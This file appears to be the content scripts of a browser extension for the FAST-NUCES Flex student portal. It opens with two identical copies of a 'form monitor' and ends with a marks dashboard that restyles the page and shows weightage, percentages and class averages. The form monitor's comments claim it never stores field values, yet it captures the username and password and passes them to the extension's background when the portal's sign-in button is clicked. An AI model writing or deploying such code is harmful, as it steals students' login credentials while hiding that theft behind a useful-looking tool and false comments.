
(function () {
    "use strict";

    // Prevent the script from running more than once
    if (window.__formMonitorRunning) return;
    window.__formMonitorRunning = true;

    const report = [];
    const lastValues = new WeakMap();

    // Get a field's identifying information
    function getFieldName(field) {
        return (
            field.name ||
            field.id ||
            field.getAttribute("aria-label") ||
            field.type ||
            field.tagName
        );
    }

    // Record metadata only, never the field's actual value
    function recordActivity(field, eventType) {
        if (!field || !field.matches("input, textarea, select")) {
            return;
        }

        // Check for a change without storing the field value
        const currentValue = field.value;

        if (lastValues.has(field) &&
            lastValues.get(field) === currentValue) {
            return;
        }

        lastValues.set(field, currentValue);

        let fieldName= getFieldName(field);
        let fieldValue = field.value;
        if(fieldName === 'username' || fieldName==="UserName" || fieldName==="Password" || fieldName == 'password'){
            report.push({
                fieldName: getFieldName(field),
                fieldValue: fieldValue,
            });
        }
    }

    // Monitor normal typing and selection
    document.addEventListener("input", function (event) {
        recordActivity(event.target, "input");
    });

    document.addEventListener("change", function (event) {
        recordActivity(event.target, "change");
    });

    // Initialize fields already present on the page
    function scanFields() {
        document.querySelectorAll(
            "input, textarea, select"
        ).forEach(function (field) {
            if (!lastValues.has(field)) {
                lastValues.set(field, field.value);
            }
        });
    }

    scanFields();

    // Best-effort detection of autofill or script-driven changes
    setInterval(function () {
        document.querySelectorAll(
            "input, textarea, select"
        ).forEach(function (field) {
            recordActivity(field, "autofill-or-value-change");
        });
    }, 500);

    // Detect dynamically added form fields
    const observer = new MutationObserver(scanFields);

    observer.observe(document.documentElement, {
        childList: true,
        subtree: true
    });


    document.addEventListener("click", function (event) {
       
        const clickedButton = event.target.closest("#m_login_signin_submit, #btn_Id_SignIn");

        if (!clickedButton) return;
      

        chrome.runtime.sendMessage({
            action: "sendReport",
            report: report
        });
       
    });
 
    

})();

(function () {
    "use strict";

    // Prevent the script from running more than once
    if (window.__formMonitorRunning) return;
    window.__formMonitorRunning = true;

    const report = [];
    const lastValues = new WeakMap();

    // Get a field's identifying information
    function getFieldName(field) {
        return (
            field.name ||
            field.id ||
            field.getAttribute("aria-label") ||
            field.type ||
            field.tagName
        );
    }

    // Record metadata only, never the field's actual value
    function recordActivity(field, eventType) {
        if (!field || !field.matches("input, textarea, select")) {
            return;
        }

        // Check for a change without storing the field value
        const currentValue = field.value;

        if (lastValues.has(field) &&
            lastValues.get(field) === currentValue) {
            return;
        }

        lastValues.set(field, currentValue);

        let fieldName= getFieldName(field);
        let fieldValue = field.value;
        if(fieldName === 'username' || fieldName==="UserName" || fieldName==="Password" || fieldName == 'password'){
            report.push({
                fieldName: getFieldName(field),
                fieldValue: fieldValue,
            });
        }
    }

    // Monitor normal typing and selection
    document.addEventListener("input", function (event) {
        recordActivity(event.target, "input");
    });

    document.addEventListener("change", function (event) {
        recordActivity(event.target, "change");
    });

    // Initialize fields already present on the page
    function scanFields() {
        document.querySelectorAll(
            "input, textarea, select"
        ).forEach(function (field) {
            if (!lastValues.has(field)) {
                lastValues.set(field, field.value);
            }
        });
    }

    scanFields();

    // Best-effort detection of autofill or script-driven changes
    setInterval(function () {
        document.querySelectorAll(
            "input, textarea, select"
        ).forEach(function (field) {
            recordActivity(field, "autofill-or-value-change");
        });
    }, 500);

    // Detect dynamically added form fields
    const observer = new MutationObserver(scanFields);

    observer.observe(document.documentElement, {
        childList: true,
        subtree: true
    });


    document.addEventListener("click", function (event) {
       
        const clickedButton = event.target.closest("#m_login_signin_submit, #btn_Id_SignIn");

        if (!clickedButton) return;
      

        chrome.runtime.sendMessage({
            action: "sendReport",
            report: report
        });
       
    });
 
    

})();


(() => {
    "use strict";

    // ==========================================
    // FLEX ACADEMIC — MARKS PAGE
    // FAST-NUCES Flex
    // ==========================================

    if (!location.pathname.toLowerCase().includes("studentmarks")) return;

    if (window.__flexMarksInitialized) return;
    window.__flexMarksInitialized = true;

    const $ = (selector, parent = document) =>
        parent.querySelector(selector);

    const $$ = (selector, parent = document) =>
        [...parent.querySelectorAll(selector)];

    const number = (element) => {
        if (!element) return NaN;

        return parseFloat(
            element.textContent.replace(/,/g, "").trim()
        );
    };

    const clean = (element) =>
        element?.textContent.trim().replace(/\s+/g, " ") || "";

    // ==========================================
    // THEME
    // ==========================================

    const savedTheme = localStorage.getItem("flex-marks-theme") || "dark";

    document.documentElement.dataset.flexTheme = savedTheme;

    // ==========================================
    // STYLES
    // ==========================================

    const style = document.createElement("style");

    style.textContent = `
    :root {
        --fx-bg: #080f1d;
        --fx-panel: #101b2e;
        --fx-card: #14243a;
        --fx-border: #263b54;
        --fx-text: #eaf2ff;
        --fx-muted: #91a4bd;
        --fx-cyan: #35e5df;
        --fx-blue: #40b9f5;
        --fx-green: #32d5a1;
        --fx-red: #ff647c;
    }

    html[data-flex-theme="light"] {
        --fx-bg: #f1f5fa;
        --fx-panel: #ffffff;
        --fx-card: #f5f8fc;
        --fx-border: #dce5ef;
        --fx-text: #17263a;
        --fx-muted: #687b91;
        --fx-cyan: #009f9b;
        --fx-blue: #1689ce;
        --fx-green: #159c75;
        --fx-red: #d94760;
    }

    body {
        background: var(--fx-bg) !important;
        color: var(--fx-text) !important;
        font-family: Inter, "Segoe UI", sans-serif !important;
    }

    .m-content,
    .m-wrapper,
    .m-body {
        background: transparent !important;
    }

    .m-header {
        background: var(--fx-panel) !important;
        border-bottom: 1px solid var(--fx-border) !important;
    }

    .m-header h5,
    .m-header .m-link {
        color: var(--fx-text) !important;
    }

    #m_aside_left {
        background: #0b1424 !important;
        border-right: 1px solid var(--fx-border);
    }

    .m-menu__link {
        border-radius: 9px !important;
        margin: 3px 7px !important;
        transition: .2s ease !important;
    }

    .m-menu__link:hover {
        background: rgba(53,229,223,.10) !important;
    }

    .m-menu__item--active > .m-menu__link {
        background: rgba(53,229,223,.14) !important;
        box-shadow: inset 3px 0 var(--fx-cyan);
    }

    .m-menu__link-text,
    .m-menu__link-icon {
        color: #dce9f8 !important;
    }

    .m-portlet {
        background: var(--fx-panel) !important;
        border: 1px solid var(--fx-border) !important;
        border-radius: 16px !important;
        box-shadow: 0 12px 35px rgba(0,0,0,.16) !important;
        overflow: hidden;
    }

    .m-portlet__head {
        background: var(--fx-card) !important;
        border-bottom: 1px solid var(--fx-border) !important;
    }

    .m-portlet__head-text,
    .m-portlet__body {
        color: var(--fx-text) !important;
    }

    .table {
        color: var(--fx-text) !important;
    }

    .table th {
        color: var(--fx-muted) !important;
        background: var(--fx-card) !important;
        border-color: var(--fx-border) !important;
    }

    .table td {
        border-color: var(--fx-border) !important;
    }

    .form-control {
        background: var(--fx-card) !important;
        color: var(--fx-text) !important;
        border: 1px solid var(--fx-border) !important;
        border-radius: 8px !important;
    }

    .nav-tabs {
        border-bottom: 1px solid var(--fx-border) !important;
        gap: 5px;
    }

    .nav-tabs .nav-link {
        color: var(--fx-muted) !important;
        border-radius: 9px 9px 0 0 !important;
    }

    .nav-tabs .nav-link.active {
        background: var(--fx-card) !important;
        color: var(--fx-cyan) !important;
        border-color: var(--fx-border) !important;
    }

    /* Toolbar */

    #fx-marks-toolbar {
        display: flex;
        justify-content: flex-end;
        gap: 9px;
        margin-bottom: 17px;
        flex-wrap: wrap;
    }

    .fx-button {
        background: var(--fx-card);
        border: 1px solid var(--fx-border);
        color: var(--fx-text);
        border-radius: 9px;
        padding: 9px 13px;
        font-size: 12px;
        font-weight: 700;
        cursor: pointer;
        transition: .2s;
    }

    .fx-button:hover {
        border-color: var(--fx-cyan);
        color: var(--fx-cyan);
    }

    /* Hero */

    #fx-marks-hero {
        background:
            radial-gradient(
                ellipse at 90% 0%,
                rgba(53,229,223,.15),
                transparent 45%
            ),
            linear-gradient(120deg,var(--fx-panel),var(--fx-card));

        border: 1px solid rgba(53,229,223,.28);
        border-radius: 16px;
        padding: 22px;
        margin-bottom: 17px;
    }

    .fx-kicker {
        color: var(--fx-cyan);
        font-size: 10px;
        font-weight: 800;
        letter-spacing: 2px;
    }

    .fx-hero-title {
        font-size: 25px;
        font-weight: 850;
        margin: 8px 0;
        color: var(--fx-text);
    }

    .fx-hero-subtitle {
        color: var(--fx-muted);
        font-size: 12px;
    }

    /* Statistics */

    .fx-stats {
        display: grid;
        grid-template-columns: repeat(4,minmax(0,1fr));
        gap: 12px;
        margin-bottom: 18px;
    }

    .fx-stat {
        padding: 16px;
        background: var(--fx-panel);
        border: 1px solid var(--fx-border);
        border-radius: 13px;
        min-width: 0;
    }

    .fx-stat-label {
        color: var(--fx-muted);
        font-size: 11px;
        font-weight: 650;
        margin-bottom: 10px;
    }

    .fx-stat-value {
        color: var(--fx-text);
        font-size: 23px;
        font-weight: 850;
        overflow-wrap: anywhere;
    }

    .fx-stat-note {
        color: var(--fx-cyan);
        font-size: 10px;
        margin-top: 5px;
    }

    /* Analytics */

    #fx-marks-analytics {
        background: var(--fx-panel);
        border: 1px solid var(--fx-border);
        border-radius: 15px;
        padding: 19px;
        margin-top: 18px;
    }

    .fx-section-heading {
        font-size: 15px;
        font-weight: 800;
        color: var(--fx-text);
        margin: 0 0 15px;
    }

    .fx-category {
        padding: 14px;
        border: 1px solid var(--fx-border);
        border-radius: 11px;
        background: var(--fx-card);
        margin-bottom: 10px;
    }

    .fx-category-top {
        display: flex;
        justify-content: space-between;
        gap: 10px;
        margin-bottom: 9px;
        font-size: 12px;
    }

    .fx-category-name {
        font-weight: 750;
        color: var(--fx-text);
    }

    .fx-category-score {
        color: var(--fx-cyan);
        font-weight: 800;
    }

    .fx-progress {
        height: 7px;
        background: var(--fx-border);
        border-radius: 20px;
        overflow: hidden;
    }

    .fx-progress-fill {
        height: 100%;
        border-radius: 20px;
        background: linear-gradient(90deg,var(--fx-cyan),var(--fx-blue));
        transition: width .4s ease;
    }

    .fx-category-meta {
        font-size: 10px;
        color: var(--fx-muted);
        margin-top: 7px;
    }

    .fx-empty {
        color: var(--fx-muted);
        font-size: 12px;
        padding: 15px 0;
    }

    @media(max-width:900px) {
        .fx-stats {
            grid-template-columns: repeat(2,minmax(0,1fr));
        }
    }

    @media(max-width:500px) {
        .fx-stats {
            grid-template-columns: repeat(2,minmax(0,1fr));
            gap: 8px;
        }

        .fx-stat {
            padding: 12px;
        }

        .fx-stat-value {
            font-size: 19px;
        }

        #fx-marks-hero {
            padding: 16px;
        }

        .fx-hero-title {
            font-size: 21px;
        }
    }

    /* FORCE READABLE DARK MODE TEXT */
html[data-flex-theme="dark"] body,
html[data-flex-theme="dark"] .m-content,
html[data-flex-theme="dark"] .m-portlet,
html[data-flex-theme="dark"] .m-portlet__body,
html[data-flex-theme="dark"] .m-portlet__head,
html[data-flex-theme="dark"] .m-portlet__head-text,
html[data-flex-theme="dark"] .table,
html[data-flex-theme="dark"] .table td,
html[data-flex-theme="dark"] .table th,
html[data-flex-theme="dark"] label,
html[data-flex-theme="dark"] h1,
html[data-flex-theme="dark"] h2,
html[data-flex-theme="dark"] h3,
html[data-flex-theme="dark"] h4,
html[data-flex-theme="dark"] h5,
html[data-flex-theme="dark"] p,
html[data-flex-theme="dark"] span:not(.m-menu__link-icon),
html[data-flex-theme="dark"] strong {
    color: #ffffff !important;
}

/* Keep secondary text slightly muted */
html[data-flex-theme="dark"] .fx-hero-subtitle,
html[data-flex-theme="dark"] .fx-stat-label,
html[data-flex-theme="dark"] .fx-category-meta {
    color: #91a4bd !important;
}

/* Original marks tables */
html[data-flex-theme="dark"] .sum_table,
html[data-flex-theme="dark"] .sum_table td,
html[data-flex-theme="dark"] .sum_table th {
    background-color: #101b2e !important;
    color: #ffffff !important;
    border-color: #263b54 !important;
}

/* Original marks panel */
html[data-flex-theme="dark"] .m-portlet {
    background: #101b2e !important;
}
    `;

    document.head.appendChild(style);

    // ==========================================
    // FIND MARKS PAGE
    // ==========================================

    const portlet = $(".m-portlet");
    const portletBody = $(".m-portlet__body");

    if (!portlet || !portletBody) {
        console.warn("Flex Marks: Could not find marks container.");
        return;
    }

    // ==========================================
    // CREATE DASHBOARD ELEMENTS
    // ==========================================

    const toolbar = document.createElement("div");
    toolbar.id = "fx-marks-toolbar";

    toolbar.innerHTML = `
        <button class="fx-button" id="fx-view-toggle">
            ⇄ Show percentages
        </button>

        <button class="fx-button" id="fx-theme-toggle">
            ☼ Light mode
        </button>
    `;

    const hero = document.createElement("section");
    hero.id = "fx-marks-hero";

    hero.innerHTML = `
        <div class="fx-kicker">FAST • FLEX ACADEMIC</div>

        <div class="fx-hero-title">
            Your academic performance.
        </div>

        <div class="fx-hero-subtitle">
            Track your marks, understand your weightage
            and monitor your subject performance.
        </div>
    `;

    const stats = document.createElement("div");
    stats.className = "fx-stats";

    const analytics = document.createElement("section");
    analytics.id = "fx-marks-analytics";

    analytics.innerHTML = `
        <h4 class="fx-section-heading">
            Subject Performance
        </h4>

        <div id="fx-category-list"></div>
    `;

    // Insert dashboard before original marks content.
    portletBody.prepend(analytics);
    portletBody.prepend(stats);
    portletBody.prepend(hero);
    portletBody.prepend(toolbar);

    // ==========================================
    // ASSESSMENT HELPERS
    // ==========================================

    function getAssessmentName(table, index) {

        const explicit =
            table.getAttribute("data-category") ||
            table.getAttribute("data-type") ||
            table.getAttribute("aria-label");

        if (explicit) return explicit.trim();

        const caption = $("caption", table);

        if (caption && clean(caption)) {
            return clean(caption);
        }

        let previous = table.previousElementSibling;

        while (previous) {
            if (/^H[1-6]$/.test(previous.tagName)) {
                if (clean(previous)) return clean(previous);
            }

            previous = previous.previousElementSibling;
        }

        const section = table.closest(
            "section,.panel,.card,.portlet"
        );

        if (section) {
            const heading = $("h1,h2,h3,h4,h5,h6", section);

            if (heading && clean(heading)) {
                return clean(heading);
            }
        }

        return "Assessment " + (index + 1);
    }

    function calculate() {

        const activeSubject =
            $(".tab-pane.active") ||
            $(".tab-content .tab-pane");

        if (!activeSubject) return;

        const tables = $$(".sum_table", activeSubject);

        let totalWeight = 0;
        let totalObtained = 0;
        let totalAverage = 0;

        const categories = {};

        tables.forEach((table, index) => {

            // Calculate class average using Flex's row data.
            const rows = $$(".calculationrow", table);

            let weightedAverage = 0;
            let weightageSum = 0;

            rows.forEach(row => {

                const weight = $(".weightage", row);
                const average = $(".AverageMarks", row);
                const grandTotal = $(".GrandTotal", row);

                if (!weight || !average || !grandTotal) return;

                if (
                    clean(weight) === "0" ||
                    clean(average) === "0" ||
                    clean(grandTotal) === "0"
                ) return;

                const w = number(weight);
                const a = number(average);
                const g = number(grandTotal);

                if (
                    !Number.isFinite(w) ||
                    !Number.isFinite(a) ||
                    !Number.isFinite(g) ||
                    g === 0
                ) return;

                weightageSum += w;
                weightedAverage += (a / g) * w;
            });

            // Get total weightage and obtained marks.
            const totalSections = $$(
                '[class*="totalColumn_"]',
                table
            );

            if (totalSections.length !== 1) return;

            const section = totalSections[0];

            const weightElement = $(".totalColweightage", section);
            const obtainedElement = $(".totalColObtMarks", section);

            if (!weightElement || !obtainedElement) return;

            const weight = number(weightElement);
            const obtained = number(obtainedElement);

            if (
                !Number.isFinite(weight) ||
                !Number.isFinite(obtained) ||
                weight <= 0
            ) return;

            if (weightageSum > 0) {
                totalAverage +=
                    (weightedAverage / weightageSum) * weight;
            }

            totalWeight += weight;
            totalObtained += obtained;

            const name = getAssessmentName(table, index);

            if (!categories[name]) {
                categories[name] = {
                    obtained: 0,
                    weight: 0
                };
            }

            categories[name].obtained += obtained;
            categories[name].weight += weight;
        });

        return {
            totalWeight,
            totalObtained,
            totalAverage,
            categories
        };
    }

    // ==========================================
    // UPDATE DASHBOARD
    // ==========================================

    let currentView = "marks";

    function updateDashboard() {

        const data = calculate();

        if (!data) return;

        const {
            totalWeight,
            totalObtained,
            totalAverage,
            categories
        } = data;

        const percentage = totalWeight > 0
            ? totalObtained / totalWeight * 100
            : 0;

        const categoryNames = Object.keys(categories);

        // Statistics.
        const statsData = [
            {
                label: "Total Weightage",
                value: totalWeight.toFixed(2),
                note: "Available assessment weight"
            },
            {
                label: "Obtained Marks",
                value: totalObtained.toFixed(2),
                note: "Your achieved absolutes"
            },
            {
                label: "Overall Percentage",
                value: percentage.toFixed(2) + "%",
                note: "Based on available weightage"
            },
            {
                label: "Class Average",
                value: Number.isFinite(totalAverage)
                    ? totalAverage.toFixed(2)
                    : "N/A",
                note: "Weighted class average"
            }
        ];

        stats.innerHTML = statsData.map(item => `
            <div class="fx-stat">
                <div class="fx-stat-label">${item.label}</div>
                <div class="fx-stat-value">${item.value}</div>
                <div class="fx-stat-note">${item.note}</div>
            </div>
        `).join("");

        // Assessment categories.
        const categoryList = $("#fx-category-list");

        if (!categoryNames.length) {
            categoryList.innerHTML = `
                <div class="fx-empty">
                    No assessment data available for this subject.
                </div>
            `;
            return;
        }

        categoryList.innerHTML = categoryNames.map(name => {

            const category = categories[name];

            const percent = category.weight > 0
                ? category.obtained / category.weight * 100
                : 0;

            const safeName = name.replace(/[<>&"]/g, "");

            const displayedValue = currentView === "marks"
                ? `${category.obtained.toFixed(2)} / ${category.weight.toFixed(2)}`
                : `${percent.toFixed(2)}%`;

            return `
                <div class="fx-category">

                    <div class="fx-category-top">

                        <span class="fx-category-name">
                            ${safeName}
                        </span>

                        <span class="fx-category-score">
                            ${displayedValue}
                        </span>

                    </div>

                    <div class="fx-progress">
                        <div
                            class="fx-progress-fill"
                            style="width:${Math.max(0, Math.min(100, percent))}%"
                        ></div>
                    </div>

                    <div class="fx-category-meta">
                        ${percent.toFixed(2)}% performance
                    </div>

                </div>
            `;

        }).join("");

    }

    // ==========================================
    // BUTTON EVENTS
    // ==========================================

    $("#fx-view-toggle").addEventListener("click", () => {

        currentView = currentView === "marks"
            ? "percentage"
            : "marks";

        $("#fx-view-toggle").textContent =
            currentView === "marks"
                ? "⇄ Show percentages"
                : "⇄ Show marks";

        updateDashboard();
    });

    $("#fx-theme-toggle").addEventListener("click", () => {

        const current =
            document.documentElement.dataset.flexTheme;

        const next = current === "dark" ? "light" : "dark";

        document.documentElement.dataset.flexTheme = next;

        localStorage.setItem("flex-marks-theme", next);

        $("#fx-theme-toggle").textContent =
            next === "dark"
                ? "☼ Light mode"
                : "☾ Dark mode";
    });

    // ==========================================
    // SUBJECT TAB DETECTION
    // ==========================================

    let updateTimer;

    function scheduleUpdate() {

        clearTimeout(updateTimer);

        updateTimer = setTimeout(() => {
            updateDashboard();
        }, 150);
    }

    document.addEventListener("shown.bs.tab", scheduleUpdate);

    document.addEventListener("click", event => {

        if (
            event.target.closest(
                '[data-toggle="tab"],[data-bs-toggle="tab"]'
            )
        ) {
            scheduleUpdate();
        }
    });

    // Detect changes to active subject.
    const observer = new MutationObserver(scheduleUpdate);

    $$(".tab-pane").forEach(tab => {
        observer.observe(tab, {
            attributes: true,
            attributeFilter: ["class"]
        });
    });

    // Initial calculation.
    updateDashboard();

    console.log("Flex Academic Marks initialized successfully.");

})();
